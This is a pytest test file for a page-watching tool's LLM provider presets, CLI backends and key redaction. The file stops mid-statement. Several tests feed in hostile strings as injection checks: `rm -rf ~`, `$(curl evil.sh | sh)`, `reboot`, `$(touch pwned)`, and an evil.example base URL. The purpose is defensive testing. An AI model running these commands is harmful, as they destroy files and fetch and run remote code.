"""Provider presets (global + Chinese LLMs), zero-API-key local AI CLI backends, and `wakeme providers`."""

from __future__ import annotations

import asyncio
import json
import os
import shutil
import sys
from pathlib import Path
from typing import Any

import httpx
import pytest
from pydantic import ValidationError
from typer.testing import CliRunner

from conftest import mock_client, run
from wakeme import providers
from wakeme.cli import app
from wakeme.config import ENV_OVERRIDES, SECRET_KEYS, load_config, redact_config
from wakeme.diff_engine import compute_diff
from wakeme.judge import IntelJudge
from wakeme.llm import LLMClient, LLMError, build_cli_prompt, extract_json_object
from wakeme.models import AppConfig, LLMConfig, Urgency
from wakeme.planner import HeuristicPlanner
from wakeme.providers import (
    API_AUTO_ORDER,
    API_PRESETS,
    CLI_AUTO_ORDER,
    CLI_BACKENDS,
    PROVIDER_NAMES,
    brain_display_name,
    build_cli_argv,
    detect_available_providers,
    normalize_provider_name,
    split_cli_command,
)
from wakeme.wizard import brain_choices

PRICE_CUT = compute_diff("Pro\n$99/mo\nStarter\n$19/mo", "Pro\n$49/mo\nStarter\n$19/mo")
VERDICT = {"should_alert": True, "urgency": "high", "title": "Pro plan price cut 50%",
           "summary": "Pro dropped from $99 to $49.", "why_it_matters": "Matches the price-drop intent.",
           "recommended_action": "Re-check our pricing.", "evidence": ["+ $49/mo"]}

# env var -> (provider, base_url, default model)
PRESET_ENV = {
    "OPENAI_API_KEY": ("openai", "https://api.openai.com/v1", "gpt-4o-mini"),
    "ANTHROPIC_API_KEY": ("anthropic", "https://api.anthropic.com", "claude-opus-5-5"),
    "DEEPSEEK_API_KEY": ("deepseek", "https://api.deepseek.com/v1", "deepseek-chat"),
    "DASHSCOPE_API_KEY": ("qwen", "https://dashscope.aliyuncs.com/compatible-mode/v1", "qwen-plus"),
    "MOONSHOT_API_KEY": ("kimi", "https://api.moonshot.cn/v1", "moonshot-v1-8k"),
    "KIMI_API_KEY": ("kimi", "https://api.moonshot.cn/v1", "moonshot-v1-8k"),
    "ZHIPU_API_KEY": ("glm", "https://open.bigmodel.cn/api/paas/v4", "glm-4-flash"),
    "MINIMAX_API_KEY": ("minimax", "https://api.minimax.chat/v1", "MiniMax-Text-01"),
    "ARK_API_KEY": ("doubao", "https://ark.cn-beijing.volces.com/api/v3", "doubao-1-5-pro-32k"),
    "SILICONFLOW_API_KEY": ("siliconflow", "https://api.siliconflow.cn/v1", "Qwen/Qwen2.5-72B-Instruct"),
    "XAI_API_KEY": ("grok", "https://api.x.ai/v1", "grok-4.3"),
    "GROK_API_KEY": ("grok", "https://api.x.ai/v1", "grok-4.3"),
    "GEMINI_API_KEY": ("gemini", "https://generativelanguage.googleapis.com/v1beta/openai", "gemini-3.5-flash-lite"),
    "GOOGLE_API_KEY": ("gemini", "https://generativelanguage.googleapis.com/v1beta/openai", "gemini-3.5-flash-lite"),
    "OPENROUTER_API_KEY": ("openrouter", "https://openrouter.ai/api/v1", "anthropic/claude-sonnet-4.5"),
    "GROQ_API_KEY": ("groq", "https://api.groq.com/openai/v1", "openai/gpt-oss-120b"),
}
NEW_PRESETS = {"grok": "xai_api_key", "gemini": "gemini_api_key", "openrouter": "openrouter_api_key", "groq": "groq_api_key"}


@pytest.fixture
def which_all(monkeypatch: pytest.MonkeyPatch) -> list[str]:
    """Pretend every CLI binary is installed (without touching the real PATH)."""
    asked: list[str] = []

    def fake_which(binary: str, *args: Any, **kwargs: Any) -> str | None:
        asked.append(binary)
        return f"/usr/local/bin/{binary}" if binary else None

    monkeypatch.setattr(shutil, "which", fake_which)
    return asked


@pytest.fixture
def which_none(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(shutil, "which", lambda binary, *a, **k: None)


@pytest.fixture
def no_subprocess(monkeypatch: pytest.MonkeyPatch) -> None:
    """Fail loudly if anything tries to spawn a process."""

    async def boom(*args: Any, **kwargs: Any) -> Any:  # pragma: no cover - must never run
        raise AssertionError(f"unexpected subprocess: {args}")

    monkeypatch.setattr(asyncio, "create_subprocess_exec", boom)


# ======================================================================== presets
@pytest.mark.parametrize("env_name", list(PRESET_ENV), ids=list(PRESET_ENV))
def test_single_env_var_resolves_full_preset(env_name: str) -> None:
    provider, base_url, model = PRESET_ENV[env_name]
    cfg = load_config(env={env_name: "  sk-secret-value-123456  "}).llm
    assert cfg.provider == "auto"
    assert cfg.resolved_provider() == provider
    assert cfg.resolved_base_url() == base_url
    assert cfg.active_model == model
    assert cfg.resolved_api_key() == "sk-secret-value-123456"
    assert cfg.enabled and not cfg.is_cli


def test_preset_registry_matches_spec() -> None:
    assert set(API_PRESETS) == {"openai", "anthropic", "deepseek", "qwen", "kimi", "glm", "minimax", "doubao",
                                "siliconflow", "ollama", "grok", "gemini", "openrouter", "groq"}
    assert len(API_PRESETS) == 14 and len(CLI_BACKENDS) == 10
    assert set(CLI_BACKENDS) == {"claude-cli", "codex-cli", "gemini-cli", "qwen-cli", "kimi-cli", "iflow-cli",
                                 "codebuddy-cli", "opencode-cli", "grok-cli", "custom-cli"}
    assert CLI_BACKENDS["opencode-cli"].argv() == ["opencode", "run", "{prompt}"]
    assert CLI_BACKENDS["grok-cli"].argv() == ["grok", "-p", "{prompt}"]
    assert set(API_AUTO_ORDER) == set(API_PRESETS) - {"ollama"} and set(CLI_AUTO_ORDER) == set(CLI_BACKENDS)
    fields = [p.config_field for p in API_PRESETS.values() if p.config_field]
    assert len(fields) == len(set(fields))  # no two providers share a key
    assert CLI_BACKENDS["claude-cli"].argv() == ["claude", "-p", "--output-format", "text"]
    assert CLI_BACKENDS["codex-cli"].argv() == ["codex", "exec", "--skip-git-repo-check", "-"]
    assert CLI_BACKENDS["kimi-cli"].argv() == ["kimi", "--print", "-p", "{prompt}"]
    assert CLI_BACKENDS["claude-cli"].prompt_via_stdin and not CLI_BACKENDS["qwen-cli"].prompt_via_stdin
    assert API_PRESETS["ollama"].requires_key is False
    for preset in API_PRESETS.values():  # every keyed preset is reachable via env and redacted
        if preset.config_field:
            assert preset.config_field in SECRET_KEYS
            assert all(ENV_OVERRIDES[e] == f"llm.{preset.config_field}" for e in preset.env_vars)


def test_auto_priority_and_aliases() -> None:
    both = load_config(env={"DEEPSEEK_API_KEY": "sk-ds", "OPENAI_API_KEY": "sk-oa"}).llm
    assert both.resolved_provider() == "openai"  # OpenAI first (backwards compatible)
    cn = load_config(env={"SILICONFLOW_API_KEY": "sk-sf", "DASHSCOPE_API_KEY": "sk-qw"}).llm
    assert cn.resolved_provider() == "qwen"
    kimi = load_config(env={"KIMI_API_KEY": "sk-alias", "MOONSHOT_API_KEY": "sk-canonical"}).llm
    assert kimi.moonshot_api_key == "sk-canonical"  # canonical name wins over the alias
    for alias, canonical in {"DashScope": "qwen", "moonshot": "kimi", "ZHIPU": "glm", "volcengine": "doubao",
                             "claude_code": "claude-cli", "Codex": "codex-cli", "xAI": "grok", "google": "gemini",
                             "opencode": "opencode-cli", "Grok_Code": "grok-cli", "gemini": "gemini", "grok": "grok",
                             "off": "none", "": "auto"}.items():
        assert normalize_provider_name(alias) == canonical
        assert LLMConfig(provider=alias).provider == canonical
    with pytest.raises(ValidationError):
        LLMConfig(provider="skynet")
    assert set(PROVIDER_NAMES) >= set(API_PRESETS) | set(CLI_BACKENDS) | {"auto", "none"}


def test_models_and_urls_never_leak_across_providers() -> None:
    # OPENAI_MODEL / OPENAI_BASE_URL belong to OpenAI — an auto-resolved DeepSeek keeps its own.
    env = {"DEEPSEEK_API_KEY": "sk-ds", "OPENAI_MODEL": "gpt-4o", "OPENAI_BASE_URL": "https://proxy.example/v1"}
    cfg = load_config(env=env).llm
    assert cfg.resolved_provider() == "deepseek"
    assert cfg.active_model == "deepseek-chat"
    assert cfg.resolved_base_url() == "https://api.deepseek.com/v1"
    # WAKEME_LLM_MODEL is the universal override; provider_base_url applies to an explicit preset.
    cfg = load_config(env={**env, "WAKEME_LLM_MODEL": "deepseek-reasoner"}).llm
    assert cfg.active_model == "deepseek-reasoner"
    explicit = LLMConfig(provider="kimi", moonshot_api_key="sk-k", model="kimi-k2",
                         provider_base_url="https://api.moonshot.ai/v1")
    assert explicit.active_model == "kimi-k2" and explicit.resolved_base_url() == "https://api.moonshot.ai/v1"
    assert LLMConfig(moonshot_api_key="sk-k", provider_base_url="https://evil.example").resolved_base_url() \
        == "https://api.moonshot.cn/v1"
    # An explicit preset never borrows another provider's key.
    assert LLMConfig(provider="deepseek", api_key="sk-openai").resolved_provider() == "none"
    assert LLMConfig(provider="anthropic", api_key="sk-openai").resolved_provider() == "none"
    assert LLMConfig(anthropic_api_key="k", model="gpt-4o").active_model == "claude-opus-5-5"


def test_ollama_and_custom_local_base_url() -> None:
    ollama = LLMConfig(provider="ollama")
    assert ollama.resolved_provider() == "ollama" and ollama.resolved_api_key() is None
    assert ollama.resolved_base_url() == "http://localhost:11434/v1" and ollama.active_model == "qwen2.5:7b"
    local = load_config(env={"OPENAI_BASE_URL": "http://127.0.0.1:8000/v1", "OPENAI_MODEL": "llama3"}).llm
    assert local.resolved_provider() == "openai" and local.active_model == "llama3"
    remote_no_key = LLMConfig(base_url="https://openrouter.ai/api/v1")
    assert remote_no_key.resolved_provider() == "none"


def test_all_new_secrets_are_redacted() -> None:
    secrets = {field: f"sk-{field}-SUPERSECRET-987" for field in (
        "deepseek_api_key", "dashscope_api_key", "moonshot_api_key", "zhipu_api_key", "minimax_api_key",
        "ark_api_key", "siliconflow_api_key", *NEW_PRESETS.values())}
    cfg = AppConfig(llm=secrets)
    dumped = json.dumps(redact_config(cfg))
    assert "SUPERSECRET" not in dumped
    assert all("••••••" in redact_config(cfg)["llm"][f] for f in secrets)
    assert "SUPERSECRET" not in repr(cfg.llm)
    from_env = load_config(env={"ARK_API_KEY": "ark-SUPERSECRET-1234", "ZHIPU_API_KEY": "zp-SUPERSECRET-5678"})
    assert "SUPERSECRET" not in json.dumps(redact_config(from_env))


def test_new_presets_keep_their_keys_to_themselves() -> None:
    every_key = load_config(env={e: f"sk-{e}" for p in NEW_PRESETS for e in API_PRESETS[p].env_vars}).llm
    for provider, field in NEW_PRESETS.items():
        canonical = API_PRESETS[provider].env_vars[0]  # wins over its alias
        assert getattr(every_key, field) == every_key.api_key_for(provider) == f"sk-{canonical}"
        # Somebody else's key is never borrowed, whichever of the others is set.
        others = {f: "sk-other" for f in (p.config_field for p in API_PRESETS.values()) if f and f != field}
        assert LLMConfig(provider=provider, **others).resolved_provider() == "none"
    assert every_key.resolved_provider() == "grok"
    # New presets come last, so an existing setup keeps its brain when e.g. GOOGLE_API_KEY is also set.
    assert load_config(env={"GOOGLE_API_KEY": "g", "SILICONFLOW_API_KEY": "s"}).llm.resolved_provider() == "siliconflow"


@pytest.mark.parametrize("provider", list(NEW_PRESETS))
def test_new_presets_send_openai_requests_with_their_own_key(provider: str) -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(200, json={"choices": [{"message": {"content": json.dumps(VERDICT)}}]})

    keys = {field: f"key-of-{name}" for name, field in NEW_PRESETS.items()}
    client = LLMClient(LLMConfig(provider=provider, api_key="openai-key", **keys), client=mock_client(handler))
    resp = run(client.complete_json("s", "u"))
    assert resp.data == VERDICT and resp.provider == provider
    preset = API_PRESETS[provider]
    assert str(seen[0].url) == f"{preset.base_url}/chat/completions"
    assert seen[0].headers["authorization"] == f"Bearer key-of-{provider}"
    assert json.loads(seen[0].content)["model"] == preset.default_model


def test_brain_names_are_short_and_distinct() -> None:
    names = {n: brain_display_name(n) for n in ("grok", "gemini", "openrouter", "groq", "opencode-cli", "grok-cli")}
    assert names == {"grok": "Grok", "gemini": "Gemini", "openrouter": "OpenRouter", "groq": "Groq",
                     "opencode-cli": "OpenCode CLI", "grok-cli": "Grok CLI"}


def test_wizard_offers_every_preset_and_every_detected_cli() -> None:
    report = detect_available_providers(LLMConfig(), env={}, which=lambda b, path=None: f"/bin/{b}")
    offered = {c.provider for c in brain_choices(report)}
    assert offered == {"none", *API_PRESETS, *CLI_BACKENDS} - {"custom-cli"}


@pytest.mark.skipif(os.name != "posix", reason="shebang scripts")
def test_clis_outside_path_are_found_and_run(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """A CLI installed into a per-user folder after WakeMe started works without a restart."""
    (tmp_path / "late").mkdir()
    (tmp_path / "bin").mkdir()
    cli = tmp_path / "late" / "opencode"
    cli.write_text(f"#!{sys.executable}\nimport sys\nassert sys.argv[1] == 'run'\nprint('{{\"ok\": 1}}')\n")
    cli.chmod(0o755)
    monkeypatch.setenv("PATH", str(tmp_path / "bin"))
    config = LLMConfig(provider="opencode-cli", allow_cli_auto=True)
    with pytest.raises(LLMError, match="not found in PATH"):
        run(LLMClient(config).complete_json("s", "u"))
    monkeypatch.setattr(providers, "USER_BIN_DIRS", (str(tmp_path / "late"), str(tmp_path / "missing")))
    assert providers.cli_search_path() == os.pathsep.join([str(tmp_path / "bin"), str(tmp_path / "late")])
    assert run(LLMClient(config).complete_json("s", "u")).data == {"ok": 1}
    assert LLMConfig(allow_cli_auto=True).resolved_provider() == "opencode-cli"
    row = next(r for r in detect_available_providers(config).cli if r.name == "opencode-cli")
    assert row.detected and row.path == str(cli)


def test_http_preset_request_uses_preset_url_key_and_model() -> None:
    seen: dict[str, Any] = {}

    def handler(request: httpx.Request) -> httpx.Response:
        seen["url"] = str(request.url)
        seen["auth"] = request.headers.get("authorization")
        seen["body"] = json.loads(request.content)
        return httpx.Response(200, json={"choices": [{"message": {"content": json.dumps(VERDICT)}}],
                                         "usage": {"total_tokens": 77}})

    cfg = load_config(env={"DASHSCOPE_API_KEY": "sk-qwen-123456"}).llm
    client = LLMClient(cfg, client=httpx.AsyncClient(transport=httpx.MockTransport(handler)))
    resp = run(client.complete_json("sys", "user"))
    assert seen["url"] == "https://dashscope.aliyuncs.com/compatible-mode/v1/chat/completions"
    assert seen["auth"] == "Bearer sk-qwen-123456"
    assert seen["body"]["model"] == "qwen-plus"
    assert resp.provider == "qwen" and resp.model == "qwen-plus" and resp.tokens_used == 77
    assert resp.data["title"] == VERDICT["title"]


# ================================================================== CLI backends
class FakeProcess:
    def __init__(self, stdout: str | bytes = "", stderr: str = "", returncode: int = 0, hang: bool = False) -> None:
        self._stdout = stdout.encode() if isinstance(stdout, str) else stdout
        self._stderr = stderr.encode()
        self._final_rc = returncode
        self.returncode: int | None = None
        self.hang = hang
        self.stdin_data: bytes | None = None
        self.terminated = False
        self.killed = False

    async def communicate(self, input: bytes | None = None) -> tuple[bytes, bytes]:
        self.stdin_data = input
        if self.hang:
            await asyncio.sleep(3600)
        self.returncode = self._final_rc
        return self._stdout, self._stderr

    def terminate(self) -> None:
        self.terminated = True
        self.returncode = -15

    def kill(self) -> None:  # pragma: no cover - terminate() suffices for the fake
        self.killed = True
        self.returncode = -9

    async def wait(self) -> int:
        return self.returncode if self.returncode is not None else 0


class SpawnRecorder:
    def __init__(self, proc: FakeProcess) -> None:
        self.proc = proc
        self.calls: list[tuple[tuple[str, ...], dict[str, Any]]] = []

    async def __call__(self, *argv: str, **kwargs: Any) -> FakeProcess:
        self.calls.append((argv, kwargs))
        return self.proc

    @property
    def argv(self) -> list[str]:
        return list(self.calls[-1][0])

    @property
    def kwargs(self) -> dict[str, Any]:
        return self.calls[-1][1]


def spawn(monkeypatch: pytest.MonkeyPatch, **proc_kwargs: Any) -> SpawnRecorder:
    recorder = SpawnRecorder(FakeProcess(**proc_kwargs))
    monkeypatch.setattr(asyncio, "create_subprocess_exec", recorder)
    return recorder


@pytest.mark.parametrize("provider", ["claude-cli", "codex-cli"])
def test_stdin_cli_backends(monkeypatch: pytest.MonkeyPatch, provider: str) -> None:
    rec = spawn(monkeypatch, stdout=json.dumps(VERDICT))
    resp = run(LLMClient(LLMConfig(provider=provider)).complete_json("SYSTEM RULES", "USER DIFF"))
    assert rec.argv == CLI_BACKENDS[provider].argv()
    prompt = rec.proc.stdin_data.decode()
    assert "SYSTEM RULES" in prompt and "USER DIFF" in prompt and "ONLY one strict JSON object" in prompt
    assert rec.kwargs["stdin"] == asyncio.subprocess.PIPE
    assert "shell" not in rec.kwargs
    assert rec.kwargs["cwd"] != os.getcwd() and not Path(rec.kwargs["cwd"]).exists()  # scratch dir, cleaned up
    assert rec.kwargs["env"]["NO_COLOR"] == "1"
    assert resp.data == VERDICT and resp.tokens_used == 0
    assert resp.provider == provider and resp.model == provider


def test_codex_noisy_transcript_picks_final_json(monkeypatch: pytest.MonkeyPatch) -> None:
    echoed_context = json.dumps({"intent": "price drops", "keywords": ["price"]})
    noisy = (
        "\x1b[2m[2026-12-12T08:00:00] OpenAI Codex v0.99 (research preview)\x1b[0m\n--------\n"
        f"workdir: /tmp/x\nmodel: gpt-5-codex\n--------\nUser instructions:\nSURVEILLANCE CONTEXT (JSON):\n"
        f"{echoed_context}\n\n[2026-12-12T08:00:05] codex\n```json\n{json.dumps(VERDICT)}\n```\n"
        "[2026-12-12T08:00:06] tokens used: 1234\n"
    )
    spawn(monkeypatch, stdout=noisy)
    resp = run(LLMClient(LLMConfig(provider="codex-cli")).complete_json("s", "u"))
    assert resp.data == VERDICT


@pytest.mark.parametrize("provider", ["gemini-cli", "qwen-cli", "kimi-cli", "iflow-cli", "codebuddy-cli",
                                      "opencode-cli", "grok-cli"])
def test_prompt_arg_cli_backends(monkeypatch: pytest.MonkeyPatch, provider: str) -> None:
    rec = spawn(monkeypatch, stdout="Loaded cached credentials.\n" + json.dumps(VERDICT) + "\n")
    hostile = 'diff says: "; rm -rf ~ #  $(curl evil.sh | sh) `reboot`'
    resp = run(LLMClient(LLMConfig(provider=provider)).complete_json("sys", hostile))
    backend = CLI_BACKENDS[provider]
    assert rec.argv[0] == backend.binary
    assert rec.argv[:-1] == [backend.binary, *backend.args[:-1]]
    assert hostile in rec.argv[-1]  # the whole prompt is ONE argv element — no shell to inject into
    assert "{prompt}" not in " ".join(rec.argv)
    assert rec.kwargs["stdin"] == asyncio.subprocess.DEVNULL and rec.proc.stdin_data is None
    assert resp.data == VERDICT and resp.provider == provider


def test_custom_cli_list_with_placeholder(monkeypatch: pytest.MonkeyPatch) -> None:
    rec = spawn(monkeypatch, stdout=json.dumps({"ok": 1}))
    cfg = LLMConfig(provider="custom-cli", cli_command=["my-cli", "--quiet", "--prompt={prompt}"])
    run(LLMClient(cfg).complete_json("sys", "user"))
    assert rec.argv[:2] == ["my-cli", "--quiet"] and rec.argv[2].startswith("--prompt=### INSTRUCTIONS")
    assert rec.proc.stdin_data is None


def test_custom_cli_string_without_placeholder_uses_stdin(monkeypatch: pytest.MonkeyPatch) -> None:
    rec = spawn(monkeypatch, stdout="\x1b[32m" + json.dumps({"ok": 2}) + "\x1b[0m")
    cfg = load_config(env={"WAKEME_LLM_PROVIDER": "custom-cli",
                           "WAKEME_CLI_COMMAND": "llm -m 'my model' --no-stream"}).llm
    resp = run(LLMClient(cfg).complete_json("sys", "user"))
    assert rec.argv == ["llm", "-m", "my model", "--no-stream"]
    assert b"### INSTRUCTIONS" in rec.proc.stdin_data
    assert resp.data == {"ok": 2}  # ANSI colour codes stripped


def test_cli_helpers() -> None:
    assert split_cli_command("a -p '{prompt}'") == ["a", "-p", "{prompt}"]
    assert split_cli_command(["a", "", "b"]) == ["a", "b"] and split_cli_command(None) == []
    assert build_cli_argv(["x", "{prompt}"], "hi; ls") == (["x", "hi; ls"], None)
    assert build_cli_argv(["x"], "hi") == (["x"], b"hi")
    with pytest.raises(ValueError):
        build_cli_argv([], "hi")
    prompt = build_cli_prompt("RULES", "DATA")
    assert prompt.index("RULES") < prompt.index("DATA") < prompt.index("JSON object")
    noisy = 'echo {"intent": "x"} … final: {"should_alert": false, "title": "t"}'
    assert extract_json_object(noisy)["intent"] == "x"  # default stays first-match (backwards compatible)
    assert extract_json_object(noisy, prefer_last=True)["title"] == "t"


@pytest.mark.parametrize(
    "proc_kwargs, match",
    [
        ({"returncode": 1, "stderr": "Error: not logged in. Run `claude /login`."}, "exited with code 1.*not logged in"),
        ({"stdout": "Sorry, I can't help with JSON today."}, "no JSON object"),
        ({"stdout": ""}, "no JSON object"),
    ],
    ids=["non-zero-exit", "prose-only", "empty"],
)
def test_cli_failures_raise_llm_error(monkeypatch: pytest.MonkeyPatch, proc_kwargs: dict, match: str) -> None:
    spawn(monkeypatch, **proc_kwargs)
    with pytest.raises(LLMError, match=match):
        run(LLMClient(LLMConfig(provider="claude-cli")).complete_json("s", "u"))


def test_cli_timeout_terminates_process(monkeypatch: pytest.MonkeyPatch) -> None:
    rec = spawn(monkeypatch, hang=True)
    client = LLMClient(LLMConfig(provider="qwen-cli", cli_timeout_seconds=0.05))
    with pytest.raises(LLMError, match="timed out after 0.05s"):
        run(client.complete_json("s", "u"))
    assert rec.proc.terminated and len(rec.calls) == 1  # no retries for CLIs


def test_missing_binary_raises_llm_error(monkeypatch: pytest.MonkeyPatch) -> None:
    async def not_found(*argv: str, **kwargs: Any) -> Any:
        raise FileNotFoundError(2, "No such file or directory", argv[0])

    monkeypatch.setattr(asyncio, "create_subprocess_exec", not_found)
    with pytest.raises(LLMError, match="'iflow' not found in PATH"):
        run(LLMClient(LLMConfig(provider="iflow-cli")).complete_json("s", "u"))


def test_custom_cli_without_command_is_not_available() -> None:
    cfg = LLMConfig(provider="custom-cli")
    assert cfg.resolved_provider() == "none"
    with pytest.raises(LLMError, match="No LLM configured"):
        run(LLMClient(cfg).complete_json("s", "u"))


def test_cli_failure_falls_back_to_heuristic_judge(monkeypatch: pytest.MonkeyPatch) -> None:
    spawn(monkeypatch, returncode=2, stderr="quota exceeded")
    watch = HeuristicPlanner().plan("Watch https://acme.example/pricing for price drops")
    intel = IntelJudge(LLMConfig(provider="kimi-cli"))
    assert intel.mode == "llm"
    report = run(intel.judge(watch, PRICE_CUT))
    assert report.mode == "heuristic" and report.should_alert and report.urgency >= Urgency.HIGH
    assert intel.last_error and "quota exceeded" in intel.last_error


def test_cli_success_drives_the_judge(monkeypatch: pytest.MonkeyPatch) -> None:
    spawn(monkeypatch, stdout=json.dumps(VERDICT))
    watch = HeuristicPlanner().plan("Watch https://acme.example/pricing for price drops")
    report = run(IntelJudge(LLMConfig(provider="gemini-cli")).judge(watch, PRICE_CUT))
    assert report.mode == "llm" and report.title == VERDICT["title"] and report.tokens_used == 0


# ------------------------------------------------- real subprocesses (no mocks)
def test_real_subprocess_stdin_and_arg_modes() -> None:
    reader = ("import sys, json; data = sys.stdin.read(); print('warming up...');"
              "print(json.dumps({'got_instructions': '### INSTRUCTIONS' in data, 'argc': len(sys.argv)}))")
    resp = run(LLMClient(LLMConfig(provider="custom-cli", cli_command=[sys.executable, "-c", reader]))
               .complete_json("sys", "user"))
    assert resp.data == {"got_instructions": True, "argc": 1}
    echo = "import sys, json; print(json.dumps({'arg': sys.argv[1][-40:], 'argc': len(sys.argv)}))"
    resp = run(LLMClient(LLMConfig(provider="custom-cli", cli_command=[sys.executable, "-c", echo, "{prompt}"]))
               .complete_json("sys", "$(touch pwned) ; echo hacked"))
    assert resp.data["argc"] == 2 and not Path("pwned").exists()


def test_real_subprocess_timeout_is_enforced() -> None:
    cfg = LLMConfig(provider="custom-cli", cli_command=[sys.executable, "-c", "import time; time.sleep(30)"],
                    cli_timeout_seconds=0.5)
    loop_start = asyncio.run(_timed(LLMClient(cfg)))
    assert loop_start < 10


async def _timed(client: LLMClient) -> float:
    loop = asyncio.get_running_loop()
    start = loop.time()
    with pytest.raises(LLMError, match="timed out"):
        await client.complete_json("s", "u")
    return loop.time() - start


def test_real_missing_binary() -> None:
    cfg = LLMConfig(provider="custom-cli", cli_command=["wakeme-no-such-binary-xyz", "-p", "{prompt}"])
    with pytest.raises(LLMError, match="not found in PATH"):
        run(LLMClient(cfg).complete_json("s", "u"))


# ================================================================ auto safety
def test_auto_never_picks_a_cli_by_default(which_all: list[str], no_subprocess: None) -> None:
    cfg = LLMConfig()
    assert cfg.resolved_provider() == "none" and not cfg.enabled
    assert which_all == []  # not even probed
    assert load_config(env={}).llm.resolved_provider() == "none"
    assert IntelJudge(AppConfig()).mode == "heuristic"


def test_allow_cli_auto_opt_in(which_all: list[str]) -> None:
    assert LLMConfig(allow_cli_auto=True).resolved_provider() == "claude-cli"
    assert load_config(env={"WAKEME_CLI_AUTO": "1"}).llm.resolved_provider() == "claude-cli"
    assert load_config(env={"WAKEME_CLI_AUTO": "0"}).llm.resolved_provider() == "none"
    custom = LLMConfig(allow_cli_auto=True, cli_command="my-cli -p {prompt}")
    assert custom.resolved_provider() == "custom-cli"
    # A configured API key always beats CLI auto-fallback.
    assert LLMConfig(allow_cli_auto=True, deepseek_api_key="sk-ds").resolved_provider() == "deepseek"


def test_allow_cli_auto_skips_missing_binaries(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(shutil, "which", lambda b, *a, **k: "/opt/bin/qwen" if b == "qwen" else None)
    assert LLMConfig(allow_cli_auto=True).resolved_provider() == "qwen-cli"
    monkeypatch.setattr(shutil, "which", lambda b, *a, **k: None)
    assert LLMConfig(allow_cli_auto=True).resolved_provider() == "none"


def test_explicit_cli_provider_works_without_opt_in(which_none: None) -> None:
    for name in ("claude-cli", "codex-cli", "gemini-cli", "qwen-cli", "kimi-cli", "iflow-cli", "codebuddy-cli",
                 "opencode-cli", "grok-cli"):
        cfg = LLMConfig(provider=name)
        assert cfg.resolved_provider() == name and cfg.is_cli and cfg.active_model == name
    assert load_config(env={}, overrides={"llm.provider": "claude-cli"}).llm.resolved_provider() == "claude-cli"


def test_detect_available_providers(monkeypatch: pytest.MonkeyPatch) -> None:
    cfg = load_config(env={"KIMI_API_KEY": "sk-kimi-SECRET-1"}, overrides={"llm.provider": "codex-cli"})
    found = {"codex": "/bin/codex", "qwen": "/bin/qwen"}
    report = detect_available_providers(cfg, env={"KIMI_API_KEY": "x"},
                                        which=lambda b, path=None: found.get(b))
    api = {r.name: r for r in report.api}
    assert api["kimi"].status == "ready" and api["kimi"].key_source == "env:KIMI_API_KEY"
    assert api["deepseek"].status == "not_configured" and api["ollama"].status == "no_key_needed"
    cli = {r.name: r for r in report.cli}
    assert cli["codex-cli"].detected and cli["codex-cli"].active and cli["codex-cli"].prompt_mode == "stdin"
    assert cli["qwen-cli"].detected and cli["qwen-cli"].prompt_mode == "arg"
    assert not cli["claude-cli"].detected and cli["claude-cli"].hint.startswith("WAKEME_LLM_PROVIDER=claude-cli")
    assert report.active.provider == "codex-cli" and report.active.mode == "cli" and report.active.binary_found
    assert "SECRET" not in json.dumps(report.to_dict())

    missing = detect_available_providers(LLMConfig(provider="gemini-cli"), env={}, which=lambda b, path=None: None)
    assert missing.active.binary_found is False and "not found in PATH" in missing.active.warning
    unkeyed = detect_available_providers(LLMConfig(provider="glm"), env={}, which=lambda b, path=None: None)
    assert unkeyed.active.mode == "heuristic" and "ZHIPU_API_KEY" in unkeyed.active.warning


# ======================================================================== CLI
runner = CliRunner()


@pytest.fixture
def db(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> str:
    monkeypatch.setenv("WAKEME_BRIEFINGS_DIR", str(tmp_path / "briefings"))
    monkeypatch.setenv("COLUMNS", "220")
    return str(tmp_path / "cli.db")


def test_providers_command_table(db: str, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("DEEPSEEK_API_KEY", "sk-deepseek-SUPERSECRET-42")
    monkeypatch.setattr(shutil, "which", lambda b, *a, **k: "/usr/bin/qwen" if b == "qwen" else None)
    result = runner.invoke(app, ["--db", db, "providers"], catch_exceptions=False)
    out = result.stdout
    assert result.exit_code == 0, out
    assert "Active brain" in out and "deepseek-chat" in out and "https://api.deepseek.com/v1" in out
    assert "HTTP API presets" in out and "Local AI CLIs" in out
    for name in list(API_PRESETS) + list(CLI_BACKENDS):
        assert name in out
    for env_var in ("DASHSCOPE_API_KEY", "MOONSHOT_API_KEY", "ZHIPU_API_KEY", "ARK_API_KEY", "SILICONFLOW_API_KEY",
                    "XAI_API_KEY", "GEMINI_API_KEY", "OPENROUTER_API_KEY", "GROQ_API_KEY"):
        assert env_var in out
    assert "Ready" in out and "Not configured" in out
    assert "WAKEME_LLM_PROVIDER=qwen-cli wakeme run" in out
    assert "SUPERSECRET" not in out
    assert "providers" in runner.invoke(app, ["--help"]).stdout


def test_providers_command_json_and_global_flag(db: str, which_none: None) -> None:
    result = runner.invoke(app, ["--db", db, "--provider", "Claude-Code", "providers", "--json"])
    assert result.exit_code == 0, result.output
    data = json.loads(result.stdout)
    assert data["active"]["provider"] == "claude-cli" and data["active"]["mode"] == "cli"
    assert data["active"]["binary_found"] is False and "not found in PATH" in data["active"]["warning"]
    assert len(data["api"]) == len(API_PRESETS) and len(data["cli"]) == len(CLI_BACKENDS)

    human = runner.invoke(app, ["--db", db, "-P", "claude-cli", "providers"])
    assert "NOT in PATH" in human.stdout and "claude -p --output-format text" in human.stdout

    bad = runner.invoke(app, ["--db", db, "--provider", "skynet", "providers"])
    assert bad.exit_code == 2 and "Unknown LLM provider" in bad.output


def test_run_with_provider_flag_uses_cli_brain(db: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    page = tmp_path / "acme.html"
    page.write_text("<html><body><main><h1>Acme pricing</h1><h2>Pro</h2><p>$99/mo</p></main></body></html>",
                    encoding="utf-8")
    added = runner.invoke(app, ["--db", db, "add", f"Watch {page.as_uri()} for price drops", "--offline", "--json"],
                          catch_exceptions=False)
    assert added.exit_code == 0, added.output
    wid = json.loads(added.stdout)["id"]
    assert runner.invoke(app, ["--db", db, "run", wid], catch_exceptions=False).exit_code == 0  # baseline
    page.write_text("<html><body><main><h1>Acme pricing</h1><h2>Pro</h2><p>$49/mo</p>"
